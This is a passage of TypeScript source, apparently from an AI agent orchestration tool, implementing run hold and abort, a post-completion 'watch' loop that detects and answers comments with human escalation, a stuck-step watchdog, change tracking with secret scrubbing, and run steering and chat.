    }
    if (run.holdRequested) return { ok: true };
    run.holdRequested = true;
    this.emitRunUpdate(run);
    this.checkpoint(run);
    return { ok: true };
  }

  /// Undo `holdRun`: withdraw a hold not yet reached, or continue a run the
  /// hold already stopped. A run paused for any OTHER reason stays paused —
  /// a checkpoint or a question is still waiting on a person, and resuming
  /// the batch is not an answer to it.
  releaseHold(args: { runId: UUID }): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    if (run.holdRequested) {
      delete run.holdRequested;
      this.emitRunUpdate(run);
      this.checkpoint(run);
    }
    if (run.state.kind === 'paused' && run.state.reason === 'held') {
      return this.resumeRun({ runId: args.runId });
    }
    return { ok: true };
  }

  abortRun(args: { runId: UUID }): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    delete run.holdRequested;
    if (run.state.kind === 'running') {
      const step = run.flowSnapshot.steps.find(s => s.id === (run.state as any).currentStepId);
      const convId = step ? run.conversationIds[stepParticipantKey(step)] : undefined;
      if (convId) {
        try {
          this.runner.stop(convId);
        } catch {
          // best-effort
        }
      }
    }
    // Nothing further will run, so any step we warmed ahead of is now a
    // process nobody will ever send to.
    for (const convId of Object.values(run.conversationIds)) {
      this.dropPrewarmed(convId);
    }
    run.state = { kind: 'aborted' };
    // If the run was aborted mid-Continue (rare but possible), the banner's
    // transient "Continuing…" signal is no longer meaningful — clear it.
    if (run.pendingContinue) {
      delete run.pendingContinue;
    }
    // A queued correction is persisted and would otherwise survive an abort
    // and resurface framed as fresh guidance on a `rerunFromStep` far later,
    // for a step context the user has long forgotten.
    if (run.pendingSteer) {
      delete run.pendingSteer;
    }
    this.emitRunUpdate(run);
    this.checkpoint(run); // terminal — save final state
    return { ok: true };
  }

  // ---------------------------------------------------------------------
  // Watch engine — post-completion "stewardship tail"
  // ---------------------------------------------------------------------

  /// Put a completed run into the `watching` state. From here the run stops
  /// doing work and periodically polls `binding` (via the named source +
  /// the user's own tools) for new comments, answering them through the
  /// chosen participant's existing conversation. Only valid on a `done` run.
  enterWatch(args: {
    runId: UUID;
    sourceId: string;
    binding: string;
    instructions?: string;
    participantId?: string;
    pollIntervalSec?: number;
    ttlHours?: number;
  }): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    // Allow starting from a completed run OR re-arming an archived one (the
    // "resume — possibly with edits" path).
    const priorWatch = run.state.kind === 'archived' ? run.state.watch : undefined;
    if (run.state.kind !== 'done' && run.state.kind !== 'archived') {
      return {
        ok: false,
        error: `A watch can only start from a completed or archived run (state: ${run.state.kind}).`,
      };
    }
    const binding = args.binding?.trim() ?? '';
    const instructions = args.instructions?.trim() || undefined;
    if (!binding && !instructions) {
      return { ok: false, error: 'A watch needs either a target to watch or instructions describing one.' };
    }
    // Default the watcher to the participant that ran the LAST step — it has
    // the freshest context of the finished work.
    const lastStep = run.flowSnapshot.steps[run.flowSnapshot.steps.length - 1];
    const participantId = args.participantId ?? lastStep?.participantId;
    if (!participantId || !run.conversationIds[participantId]) {
      return { ok: false, error: `Participant "${participantId}" has no conversation in this run.` };
    }
    const pollIntervalMs = Math.max(
      FlowRuntimeImpl.WATCH_MIN_POLL_MS,
      args.pollIntervalSec ? args.pollIntervalSec * 1000 : FlowRuntimeImpl.WATCH_DEFAULT_POLL_MS,
    );
    // When re-arming an archived watch on the SAME target, carry over the
    // answered-id dedup set / log / tally so it picks up where it left off and
    // doesn't re-answer comments it already handled. If the target
    // (source+binding) changed — e.g. the user fixed a typo — start fresh,
    // because the old answered ids no longer apply.
    const sameTarget =
      !!priorWatch && priorWatch.sourceId === (args.sourceId || 'ai') && priorWatch.binding === binding;
    // The detect tier runs on a cheap/fast same-backend model so the frequent
    // no-op ticks are near-free; the answer tier uses the participant's full
    // model. Same-target resume keeps the prior detect model.
    const participant = run.flowSnapshot.participants?.find((p) => p.id === participantId);
    const fullModel = effectiveParticipantModel(run, participantId);
    const watchModel =
      participant ? cheapDetectModel(participant.backend, fullModel) : fullModel;
    const watch: WatchState = {
      sourceId: args.sourceId || 'ai',
      binding,
      instructions,
      participantId,
      watchModel,
      pollIntervalMs,
      expiresAt: args.ttlHours && args.ttlHours > 0 ? Date.now() + args.ttlHours * 3_600_000 : undefined,
      answered: sameTarget ? priorWatch!.answered : 0,
      escalated: sameTarget ? priorWatch!.escalated : false,
      answeredIds: sameTarget ? priorWatch!.answeredIds : undefined,
      log: sameTarget ? priorWatch!.log : undefined,
    };
    if (sameTarget && priorWatch!.watchModel) watch.watchModel = priorWatch!.watchModel;
    run.state = { kind: 'watching', watch };
    this.emitRunUpdate(run);
    this.checkpoint(run);
    this.ensureWatchTimer();
    return { ok: true };
  }

  /// End a watched run. The off-switch for the stewardship tail — keeps the
  /// final tally so the UI can still show "answered N". Also a clean no-op
  /// terminal for a run that was never watching (just marks it archived).
  archiveRun(args: { runId: UUID }): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    // Preserve a previously-saved watch when re-archiving an already-archived
    // run. archiveRun can fire more than once on the same run (e.g. a quick
    // double-click on Archive, or a click on a stale card after the run was
    // already archived) because the Archive button isn't debounced and state
    // propagates back to the renderer asynchronously. Only the FIRST call sees
    // `watching`; if a later call fell through to `undefined` here it would
    // clobber the saved watch, leaving an archived run with no `watch` and so
    // no way to resume it.
    const watch =
      run.state.kind === 'watching'
        ? run.state.watch
        : run.state.kind === 'archived'
          ? run.state.watch
          : undefined;
    // If a tick is in flight, stop the watcher's subprocess so it doesn't
    // post a stray reply after the user closed the watch.
    if (run.state.kind === 'watching' && this.watchTicking.has(run.id)) {
      // A detect tick runs on the throwaway conversation, an answer tick on
      // the participant's — stop the one that's actually in flight.
      const convId =
        this.watchPhase.get(run.id) === 'detect'
          ? this.watchDetectConv.get(run.id)
          : run.conversationIds[run.state.watch.participantId];
      if (convId) {
        try {
          this.runner.stop(convId);
        } catch {
          // best-effort
        }
      }
    }
    this.watchTicking.delete(run.id);
    this.watchPhase.delete(run.id);
    this.watchBuffers.delete(run.id);
    this.releaseWatchDetectConv(run.id);
    // The run is terminal now — drop its conversation routing entries so
    // observeEvent doesn't keep resolving them to an archived run. A resume
    // re-registers the watcher conversation via watchTick.
    for (const cid of Object.values(run.conversationIds)) {
      this.dropPrewarmed(cid);
      this.convIdToRun.delete(cid);
    }
    run.state = { kind: 'archived', watch };
    this.emitRunUpdate(run);
    this.checkpoint(run);
    return { ok: true };
  }

  /// Whether worker runs keep what they change outside the server. Only an
  /// org server turns it on (cli/serve.ts): its console is what shows it.
  keepRunChanges = false;

  /// Calls a worker run made of tools that don't only read, by run and call
  /// id, until their result comes back. In memory only: the arguments are
  /// read once, to say the change in a few words, and never kept.
  private readonly changeCalls = new Map<string, { tool: string; input: string; at: number }>();

  /// A change as a run keeps it: a few words, its detail scrubbed of secrets.
  private static keptChange(tool: string, input: string, at: number): RunChange {
    const c = describeChange(tool, input, at);
    return c.detail ? { ...c, detail: scrubOutbound(c.detail) } : c;
  }

  /// What a worker run changes outside the server, as it happens: a call of
  /// an MCP tool that doesn't only read, once its result comes back without
  /// an error. Kept on the run (the newest 40), so its thread can say what
  /// changed instead of only that it finished.
  private noteChanges(run: FlowRun, events: Array<{ kind: StreamEventKind }>): void {
    // Kept from its first event on, even empty: an empty list says nothing
    // changed, where a run from before this was kept says nothing either way.
    if (!run.changed) run.changed = [];
    for (const ev of events) {
      if (ev.kind.type === 'assistant' && !ev.kind.info.isPartial) {
        for (const u of ev.kind.info.toolUses) {
          if (u.name.startsWith('mcp__') && !isReadOnlyMcpTool(u.name)) this.changeCalls.set(`${run.id}:${u.id}`, { tool: u.name, input: (u.inputJSON ?? '').slice(0, 4000), at: Date.now() });
        }
      } else if (ev.kind.type === 'toolResult') {
        for (const r of ev.kind.results) {
          const key = `${run.id}:${r.id}`;
          const call = this.changeCalls.get(key);
          if (!call) continue;
          this.changeCalls.delete(key);
          if (r.isError) continue;
          run.changed = [...(run.changed ?? []), FlowRuntimeImpl.keptChange(call.tool, call.input, Date.now())].slice(-40);
          this.checkpoint(run);
        }
      }
    }
    // A call whose result never came (the run died mid-call) is let go
    // after an hour, so nothing piles up over a long-running server.
    if (this.changeCalls.size > 100) {
      const stale = Date.now() - 60 * 60_000;
      for (const [k, c] of this.changeCalls) if (c.at < stale) this.changeCalls.delete(k);
    }
  }

  /// Runs from before changes were kept as they happened: what they changed,
  /// read back from their steps' session transcripts, within each run's own
  /// time. Only finished worker runs started after since that have none yet; one
  /// whose transcripts are gone stays unknown, and is tried again next time.
  /// Read back what past worker runs changed from their session transcripts,
  /// for runs since `since` with no record yet. Async, one run at a time and
  /// yielding between them, so a first start after upgrading doesn't hold
  /// the event loop (Slack, the control plane, live runs) while it reads.
  /// At most `limit` runs a call; the rest wait for the next start. A run
  /// with no transcript left is recorded as having changed nothing, so it
  /// isn't looked for again on every start.
  async backfillChanges(
    transcript: (sessionId: string) => Promise<string[] | null>,
    since: number,
    opts: { limit?: number; yieldEach?: () => Promise<void> } = {},
  ): Promise<{ runs: number; changes: number; left: number }> {
    const limit = opts.limit ?? 200;
    const pause = opts.yieldEach ?? (() => new Promise<void>((r) => setImmediate(r)));
    const due = [...this.runs.values()].filter((run) => run.workerId && !run.trial && !run.changed && run.createdAt >= since && run.state.kind !== 'running');
    let runs = 0, changes = 0;
    for (const run of due.slice(0, limit)) {
      await pause();
      // Changed while this waited: a live run records its own.
      if (run.changed || run.state.kind === 'running' || this.runs.get(run.id) !== run) continue;
      const ids = [...new Set(Object.values(run.sessionIdsByParticipant ?? {}))];
      const found: string[][] = [];
      for (const id of ids) {
        const lines = await transcript(id);
        if (lines) found.push(lines);
      }
      if (run.changed) continue;
      const end = Math.max(run.createdAt, ...run.attempts.map((a) => a.endedAt ?? a.startedAt ?? run.createdAt)) + 60_000;
      const list = found
        .flatMap((lines) => changesFromTranscript(lines, run.createdAt - 1000, end, isReadOnlyMcpTool))
        .sort((a, b) => a.at - b.at)
        .map((c) => (c.detail ? { ...c, detail: scrubOutbound(c.detail) } : c))
        .slice(-40);
      run.changed = list;
      saveRun(run);
      runs++;
      changes += list.length;
    }
    return { runs, changes, left: Math.max(0, due.length - limit) };
  }

  /// Note that the run's executing step is still alive. Any event on one
  /// of its conversations counts — the watchdog only cares about total
  /// silence, not about progress.
  private markStepActivity(runId: UUID): void {
    const run = this.runs.get(runId);
    if (!run || run.state.kind !== 'running') return;
    this.stepActivity.set(runId, Date.now());
  }

  /// Lazily start the step watchdog. Idempotent; `unref` so it never holds
  /// the process open on its own.
  private ensureStepWatchdog(): void {
    if (this.stepWatchdogTimer) return;
    this.stepWatchdogTimer = setInterval(
      () => this.sweepStuckSteps(),
      FlowRuntimeImpl.STEP_WATCHDOG_SWEEP_MS,
    );
    this.stepWatchdogTimer.unref?.();
  }

  /// Fail any step that has gone completely silent past the timeout. This
  /// is the runtime's only escape from `running` that doesn't depend on the
  /// backend saying something: a CLI that dies without a closing event, or
  /// a send that never reaches one, used to wedge the run permanently (its
  /// state isn't even checkpointed, so a restart couldn't recover it
  /// either). Routing through `handleStepFailure` means the run lands in
  /// the same recoverable failure-pause a rejected step gets — the user can
  /// re-run the step or override forward.
  private sweepStuckSteps(now = Date.now()): void {
    let anyRunning = false;
    for (const run of Array.from(this.runs.values())) {
      if (run.state.kind !== 'running') {
        this.stepActivity.delete(run.id);
        continue;
      }
      anyRunning = true;
      if (run.waitingForPlace || this.readyingRuns.has(run.id)) {
        // Quiet because it hasn't started: the clock starts at its send.
        this.stepActivity.delete(run.id);
        continue;
      }
      const last = this.stepActivity.get(run.id);
      if (last == null) {
        // First sighting (e.g. a run restored mid-flight) — start its clock
        // here rather than declaring it stuck on the strength of no record.
        this.stepActivity.set(run.id, now);
        continue;
      }
      const stepId = run.state.currentStepId;
      const message = stuckStepMessage({
        stepId,
        silentMs: now - last,
        timeoutMs: FlowRuntimeImpl.STEP_SILENCE_TIMEOUT_MS,
      });
      if (!message) continue;
      const step = run.flowSnapshot.steps.find((s) => s.id === stepId);
      if (!step) continue;
      log('warn', 'flows.stepWatchdog', `run=${run.id} ${message}`);
      this.stepActivity.delete(run.id);
      this.finishAttempt(run, stepId, { outcome: 'error', errorMessage: message });
      this.handleStepFailure(run.id, step, message);
    }
    if (!anyRunning && this.stepWatchdogTimer) {
      clearInterval(this.stepWatchdogTimer);
      this.stepWatchdogTimer = null;
    }
  }

  /// Lazily start the single sweep timer. Idempotent. Uses `unref` so the
  /// timer never keeps the process alive on its own.
  private ensureWatchTimer(): void {
    if (this.watchTimer) return;
    this.watchTimer = setInterval(() => this.sweepWatchers(), FlowRuntimeImpl.WATCH_SWEEP_MS);
    this.watchTimer.unref?.();
  }

  /// One sweep: archive any expired watches, then fire a tick for each
  /// watching run that's due and not already ticking.
  private sweepWatchers(): void {
    const now = Date.now();
    let anyWatching = false;
    for (const run of this.runs.values()) {
      if (run.state.kind !== 'watching') continue;
      anyWatching = true;
      const w = run.state.watch;
      if (w.expiresAt && now >= w.expiresAt) {
        this.archiveRun({ runId: run.id });
        continue;
      }
      if (this.watchTicking.has(run.id)) continue;
      const due = (w.lastTickAt ?? 0) + w.pollIntervalMs;
      if (now >= due) void this.watchTick(run.id);
    }
    // Nothing left to watch — stop the timer; enterWatch re-arms it.
    if (!anyWatching && this.watchTimer) {
      clearInterval(this.watchTimer);
      this.watchTimer = null;
    }
  }

  /// Mint a fresh throwaway conversation for a detect tick, releasing any
  /// previous one. Fresh per tick rather than reused: a reused detect
  /// conversation would accumulate its own tick history and reproduce exactly
  /// the unbounded growth this split exists to remove. The cost is a cold
  /// start per tick, which is free at a 60s floor — nothing is waiting on it.
  private mintWatchDetectConv(runId: UUID): UUID {
    this.releaseWatchDetectConv(runId);
    const convId = randomUUID();
    this.watchDetectConv.set(runId, convId);
    this.convIdToRun.set(convId, runId);
    return convId;
  }

  /// Tear down the run's detect conversation: stop its subprocess and drop its
  /// routing entry. Safe to call when there isn't one.
  private releaseWatchDetectConv(runId: UUID): void {
    const prev = this.watchDetectConv.get(runId);
    if (!prev) return;
    this.watchDetectConv.delete(runId);
    this.convIdToRun.delete(prev);
    this.dropPrewarmed(prev);
    try {
      this.runner.stop(prev);
    } catch {
      // best-effort — the tick is over either way
    }
  }

  /// Fire one DETECT tick: send the source's detect prompt to the watcher
  /// participant's conversation on the cheap watch model. The reply streams
  /// back through `observeEvent`, which calls `onWatchTickFinished` when it
  /// drains. Detect posts nothing — it only decides whether anything needs
  /// the (expensive) answer pass.
  private async watchTick(runId: UUID): Promise<void> {
    const run = this.runs.get(runId);
    if (!run || run.state.kind !== 'watching') return;
    const w = run.state.watch;
    const participant = run.flowSnapshot.participants.find((p) => p.id === w.participantId);
    // The participant conversation isn't what detect sends on any more, but it
    // is still required: escalation hands off to the answer pass, which runs
    // there. Without it a watch could detect forever and never reply, so back
    // off rather than tick blind.
    if (!participant || !run.conversationIds[w.participantId]) {
      w.lastTickAt = Date.now();
      return;
    }
    const convId = this.mintWatchDetectConv(runId);
    const source = getWatchSource(w.sourceId);
    const prompt = source.buildDetectPrompt({
      binding: w.binding,
      answeredIds: w.answeredIds,
      instructions: w.instructions,
      workSummary: this.summarizeWork(run),
    });
    this.watchTicking.add(runId);
    this.watchPhase.set(runId, 'detect');
    this.watchBuffers.set(runId, '');
    // Detect runs on the cheap watch model (the frequent no-op case). Falls
    // back to the participant's full model when no cheap model was resolved.
    const detectModel = w.watchModel || effectiveParticipantModel(run, w.participantId);
    const sendResult = this.sendWatchTurn({
      convId,
      backend: participant.backend,
      cwd: run.projectPath,
      allowedDirs: this.runAllowedDirs(run),
      sandboxed: this.sandboxFlowWrites(run),
      model: detectModel,
      prompt,
      displayText: flowNote(`Watching ${w.binding || 'follow-ups'} — checking for new comments…`),
    });
    if (!sendResult.ok) {
      this.watchTicking.delete(runId);
      this.watchPhase.delete(runId);
      this.watchBuffers.delete(runId);
      this.releaseWatchDetectConv(runId);
      w.lastTickAt = Date.now(); // back off; the sweep retries next interval
      w.lastNote = `Watch tick could not start: ${sendResult.error}`;
      this.emitRunUpdate(run);
      this.checkpoint(run);
    }
  }

  /// Fire the ANSWER pass after detect escalated: same conversation, but the
  /// participant's FULL model, told to post a grounded reply. `detected` is
  /// the detect pass's note describing what to answer.
  private sendWatchAnswer(runId: UUID, detected: string): void {
    // Detect is done and the answer pass runs on the participant's
    // conversation, so the throwaway one has no further use.
    this.releaseWatchDetectConv(runId);
    const run = this.runs.get(runId);
    if (!run || run.state.kind !== 'watching') return;
    const w = run.state.watch;
    const participant = run.flowSnapshot.participants.find((p) => p.id === w.participantId);
    const convId = run.conversationIds[w.participantId];
    if (!participant || !convId) {
      this.finalizeWatchTick(runId, null);
      return;
    }
    const source = getWatchSource(w.sourceId);
    const prompt = source.buildAnswerPrompt({
      binding: w.binding,
      answeredIds: w.answeredIds,
      instructions: w.instructions,
      workSummary: this.summarizeWork(run),
      detected,
    });
    this.watchPhase.set(runId, 'answer');
    this.watchBuffers.set(runId, '');
    const sendResult = this.sendWatchTurn({
      convId,
      backend: participant.backend,
      cwd: run.projectPath,
      allowedDirs: this.runAllowedDirs(run),
      sandboxed: this.sandboxFlowWrites(run),
      model: effectiveParticipantModel(run, w.participantId),
      prompt,
      displayText: flowNote(`Answering on ${w.binding || 'the watched item'}…`),
    });
    if (!sendResult.ok) {
      // Couldn't launch the answer pass — a real question is going unanswered,
      // so escalate to the human (needsWork → finalizeWatchTick notifies) rather
      // than letting it pass silently. The question's id never lands in the
      // answered set, so it's re-detected on the next tick.
      this.finalizeWatchTick(runId, {
        answered: 0,
        needsWork: true,
        note: `A new comment needs a reply, but the answer pass could not start: ${sendResult.error}`,
      });
    }
  }

  /// Shared `runner.send` for both watch tiers — same unattended config
  /// (bypassPermissions, no reviewer, unrestricted tools). Answer-only is
  /// enforced by the prompt contract, not the permission mode: for non-Ollama
  /// backends overcli can't restrict the CLI's tool surface, and the watch
  /// runs unattended, so we rely on the "do not change anything" contract.
  private sendWatchTurn(args: {
    convId: UUID;
    backend: Backend;
    cwd: string;
    allowedDirs: string[];
    sandboxed: boolean;
    model: string;
    prompt: string;
    displayText: string;
  }): ReturnType<RunnerManager['send']> {
    this.noteConvModel(args.convId, args.backend, args.model);
    return this.runner.send({
      conversationId: args.convId,
      prompt: args.prompt,
      displayText: args.displayText,
      backend: args.backend,
      cwd: args.cwd,
      sandboxFsWrites: args.sandboxed,
      allowedDirs: args.allowedDirs,
      model: args.model,
      permissionMode: 'bypassPermissions',
      reviewBackend: null,
      reviewMode: null,
      reviewModel: null,
      reviewPersona: null,
      enabledTools: undefined,
    });
  }

  /// A drained tick turn. Detect → maybe escalate to the answer pass;
  /// answer (or a no-escalation detect) → finalize.
  private onWatchTickFinished(runId: UUID): void {
    const run = this.runs.get(runId);
    const phase = this.watchPhase.get(runId);
    const text = this.watchBuffers.get(runId) ?? '';
    this.watchBuffers.delete(runId);
    if (!run || run.state.kind !== 'watching') {
      this.watchTicking.delete(runId);
      this.watchPhase.delete(runId);
      this.releaseWatchDetectConv(runId);
      return;
    }
    const report = parseWatchReport(text);

    // A tick that DID reach its tools clears any prior "can't reach tools"
    // escalation, so the next genuine outage notifies again.
    if (report && !report.toolsUnavailable && run.state.watch.toolsUnreachable) {
      run.state.watch.toolsUnreachable = false;
    }

    // Self-heal: the detect model couldn't reach the source's tools (e.g. it
    // can't drive the deferred Atlassian/Slack MCP). Climb ONE rung of the
    // detect ladder (cheapest → … → the participant's full model) so the next
    // tick tries a more capable model, then finalize this (wasted) tick. If
    // we're already on the top rung the tool is genuinely unreachable — notify
    // the user once (so a broken watch surfaces instead of silently spinning)
    // and keep going.
    if (phase === 'detect' && report?.toolsUnavailable) {
      const w = run.state.watch;
      const participant = run.flowSnapshot.participants.find((p) => p.id === w.participantId);
      const full = effectiveParticipantModel(run, w.participantId);
      const ladder = participant ? detectModelLadder(participant.backend, full) : [];
      const idx = ladder.indexOf(w.watchModel ?? ladder[0]);
      const next = idx >= 0 ? ladder[idx + 1] : undefined;
      if (participant && next && next !== w.watchModel) {
        // Still have a stronger model to try.
        w.watchModel = next;
        report.note = `${report.note} — couldn't reach tools, escalated detect to ${friendlyModelLabel(participant.backend, next)}.`;
      } else if (!w.toolsUnreachable) {
        // Top of the ladder and still can't reach the tools — surface it once.
        w.toolsUnreachable = true;
        const label = w.binding || 'your watch';
        notifyWatch(
          `Overcli watch can't reach its tools — ${label}`,
          report.note ||
            'The watcher has no working tool to reach the target. Check that the connector/MCP is installed and authenticated.',
        );
      }
      this.finalizeWatchTick(runId, report);
      return;
    }

    // Detect found a genuine question → run the premium answer pass. Note we
    // do NOT gate this on `!needsWork`: a tick can have BOTH an answerable
    // question AND a standing work request, and a ticket with an open work
    // item would otherwise suppress answering forever (every tick reports
    // needsWork=true). The answer pass answers the question and re-reports
    // needsWork itself, so the human still gets escalated — both happen,
    // independently.
    if (phase === 'detect' && report?.answerNeeded) {
      this.sendWatchAnswer(runId, report.note);
      return;
    }

    this.finalizeWatchTick(runId, report);
  }

  /// Record the comment ids the watcher replied to so they're never answered
  /// again. Capped to bound the persisted run.
  private static readonly WATCH_ANSWERED_CAP = 200;
  private appendAnsweredIds(w: WatchState, ids: string[] | undefined): void {
    if (!ids?.length) return;
    const merged = [...(w.answeredIds ?? []), ...ids];
    // Dedupe (last-wins order preserved) and cap to the most recent.
    w.answeredIds = Array.from(new Set(merged)).slice(-FlowRuntimeImpl.WATCH_ANSWERED_CAP);
  }

  /// Close out a tick: fix the baseline (first tick), record answered ids,
  /// bump counters, log, notify / escalate, checkpoint. `report` is null when
  /// the turn produced no parsable block.
  private finalizeWatchTick(runId: UUID, report: WatchTickReport | null): void {
    this.watchTicking.delete(runId);
    this.watchPhase.delete(runId);
    this.releaseWatchDetectConv(runId);
    const run = this.runs.get(runId);
    if (!run || run.state.kind !== 'watching') return;
    const w = run.state.watch;
    w.lastTickAt = Date.now();

    if (!report) {
      w.lastNote = 'Watch tick produced no report block.';
      this.appendWatchLog(w, { at: w.lastTickAt, answered: 0, needsWork: false, note: w.lastNote });
      this.emitRunUpdate(run);
      this.checkpoint(run);
      return;
    }
    this.appendAnsweredIds(w, report.answeredIds);
    if (report.answered > 0) w.answered += report.answered;
    w.lastNote = report.note;
    this.appendWatchLog(w, {
      at: w.lastTickAt,
      answered: report.answered,
      needsWork: report.needsWork,
      note: report.note,
    });

    const label = w.binding || 'your watch';
    if (report.answered > 0) {
      notifyWatch(`Overcli watch — ${label}`, report.note || `Answered ${report.answered} comment(s).`);
    }
    if (report.needsWork) {
      // Escalation is the trust boundary: the watcher saw work being asked
      // for, did NOT do it, and pulls the human back in. Notify loudly the
      // first time; keep the flag so the UI shows "needs you".
      if (!w.escalated) {
        notifyWatch(
          `Overcli watch needs you — ${label}`,
          report.note || 'A comment requests work. Reopen the flow to act.',
        );
      }
      w.escalated = true;
    }
    this.emitRunUpdate(run);
    this.checkpoint(run);
  }

  /// Append a tick to the watch log, capped to the most recent entries so a
  /// long-lived watch can't grow the persisted run unbounded.
  private static readonly WATCH_LOG_CAP = 50;
  private appendWatchLog(w: WatchState, entry: WatchTickLogEntry): void {
    const log = w.log ?? [];
    log.push(entry);
    w.log = log.slice(-FlowRuntimeImpl.WATCH_LOG_CAP);
  }

  /// A short grounding blurb describing what the flow accomplished, fed to
  /// every watch tick so the watcher answers from the real work rather than
  /// guessing. Kept compact — the participant's own conversation already
  /// holds the full transcript.
  private summarizeWork(run: FlowRun): string {
    const parts: string[] = [];
    const prompt = run.userPrompt?.trim();
    if (prompt) parts.push(`Original request: ${prompt.slice(0, 600)}`);
    const artifactNames = Object.keys(run.artifacts);
    if (artifactNames.length > 0) {
      parts.push(`Artifacts produced: ${artifactNames.join(', ')}.`);
    }
    return parts.join('\n') || '(this run produced no recorded artifacts)';
  }

  // ---------------------------------------------------------------------
  // Internals
  // ---------------------------------------------------------------------

  /// Set (or clear) the per-participant model override for a run. Pass
  /// `null`/empty to revert to the participant's declared model. The
  /// override drives all subsequent turns for that participant (step
  /// orchestration, finalize, question-answers, hijack) and is persisted
  /// so it survives a restart. Emits a run update so the renderer's
  /// synthesized conversation + badge reflect the change immediately.
  setModelOverride(
    runId: UUID,
    participantId: string,
    model: string | null,
  ): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(runId);
    if (!run) return { ok: false, error: `Run ${runId} not found.` };
    const participant = run.flowSnapshot.participants?.find((p) => p.id === participantId);
    if (!participant) {
      return { ok: false, error: `Participant "${participantId}" not in run.` };
    }
    if (participant.backend !== 'ollama' && model && !isSupportedPremiumModel(participant.backend, model)) {
      return {
        ok: false,
        error: `Model "${model}" is not supported for backend "${participant.backend}".`,
      };
    }
    const next = { ...(run.modelOverrides ?? {}) };
    const trimmed = model?.trim();
    if (!trimmed || trimmed === participant.model) {
      if (!(participantId in next)) return { ok: true }; // already declared
      delete next[participantId];
    } else {
      if (next[participantId] === trimmed) return { ok: true };
      next[participantId] = trimmed;
    }
    run.modelOverrides = Object.keys(next).length > 0 ? next : undefined;
    this.checkpoint(run);
    this.emitRunUpdate(run);
    return { ok: true };
  }

  /// Set (or clear) Claude in Chrome for this run. Spawn-time on the CLI,
  /// so the next turn respawns with `--chrome` — which is what we want,
  /// since the extension attaches at startup.
  setChrome(runId: UUID, chrome: boolean | null): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(runId);
    if (!run) return { ok: false, error: `Run ${runId} not found.` };
    const next = chrome ?? undefined;
    if (run.chrome === next) return { ok: true };
    run.chrome = next;
    this.checkpoint(run);
    this.emitRunUpdate(run);
    return { ok: true };
  }

  /// Give a run its own display title. Purely cosmetic — nothing in the
  /// runtime reads it — so it's safe at any point in a run's life,
  /// including mid-step. An empty/blank title clears the override and the
  /// UI falls back to the prompt-derived name.
  renameRun(args: { runId: UUID; title: string }): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    const trimmed = args.title.trim().slice(0, MAX_RUN_TITLE_LENGTH);
    const next = trimmed || undefined;
    if (run.title === next) return { ok: true };
    run.title = next;
    this.checkpoint(run);
    this.emitRunUpdate(run);
    return { ok: true };
  }

  /// Record that the user just typed at this run. Hijack turns go out over
  /// the generic `runner:send` path, which is conversation-shaped and knows
  /// nothing about runs — so without this the run's only user-driven
  /// timestamps are its launch and a Continue, and the sidebar orders a run
  /// you have been chatting with for ten minutes by when it started.
  /// Display-only: nothing in orchestration reads it.
  noteUserTurn(args: { runId: UUID }): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    run.lastUserTurnAt = Date.now();
    this.checkpoint(run);
    this.emitRunUpdate(run);
    return { ok: true };
  }

  /// Add a document to a run from outside its steps: what the server did
  /// after it finished (the branches it pushed, say). Shown with the run's
  /// own artifacts, and read like them.
  attachArtifact(runId: UUID, name: string, body: string): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(runId);
    if (!run) return { ok: false, error: `Run ${runId} not found.` };
    run.artifacts = { ...run.artifacts, [name]: { name, kind: 'markdown', body, producedByStepId: 'overcli', producedAt: Date.now() } };
    this.checkpoint(run);
    this.emitRunUpdate(run);
    return { ok: true };
  }

  /// Queue a course correction for the next step to run. Valid while a step
  /// is running AND while the run is paused: a pause is the moment the user
  /// is most likely to want to correct what happens next, and the pending
  /// step is known exactly. Only a finished run has nothing left to steer.
  /// Empty text withdraws a queued steer.
  /// `by` and `said`: a person's message (the org's tellRun), logged on the
  /// run as `told` for the thread; `text` is what the next step reads.
  steerRun(args: { runId: UUID; text: string; by?: string; said?: string }): { ok: true } | { ok: false; error: string } {
    const run = this.runs.get(args.runId);
    if (!run) return { ok: false, error: `Run ${args.runId} not found.` };
    if (run.state.kind !== 'running' && run.state.kind !== 'paused') {
      return { ok: false, error: 'This run has finished — there is no next step to correct.' };
    }
    const text = args.text.trim().slice(0, 2000);
    if (!text) {
      delete run.pendingSteer;
    } else {
      run.pendingSteer = {
        text,
        at: Date.now(),
        // Only meaningful when a step was actually mid-flight: it becomes
        // "Received while step X was running" in the block. A pause has no
        // running step, and `buildSteerBlock` drops the clause when absent.
        queuedDuringStepId:
          run.state.kind === 'running' ? run.state.currentStepId : undefined,
      };
      // Holding a correction is the user driving the run just as much as a
      // hijack turn is. Withdrawing one isn't, so only the set case stamps.
      run.lastUserTurnAt = run.pendingSteer.at;
      if (args.by) {
        const told = { by: args.by, text: (args.said ?? text).slice(0, 2000), at: run.pendingSteer.at, ...(run.pendingSteer.queuedDuringStepId ? { stepId: run.pendingSteer.queuedDuringStepId } : {}) };
        run.told = [...(run.told ?? []), told].slice(-50);
      }
    }
    this.checkpoint(run);
    this.emitRunUpdate(run);
    return { ok: true };
  }

  /// A message to a finished run, answered by whoever ran its last step: it
  /// is still sitting in that conversation with the work in front of it, so
  /// a follow-up ("why that one?", "now split it by region") is a turn of
  /// that conversation rather than a new errand planned from scratch. Same
  /// permissions as the step had; the run's own rules for its tools apply as
  /// they did. Resolves with what it said, once its turn has ended.
  /// `stepId`: whoever ran that step instead, e.g. the one that changed the
  /// code, carrying on a CI fix in the run's own checkout.
  async chatWithRun(args: { runId: UUID; text: string; attachments?: Attachment[]; timeoutMs?: number; stepId?: string }): Promise<{ ok: true; reply: string } | { ok: false; error: string }> {
    const places = this.codePlaces;
    const run = this.runs.get(args.runId);
    // It carries on in the run's checkout with all its step could do there,
    // edits and builds included, so it waits for a place like any code run.
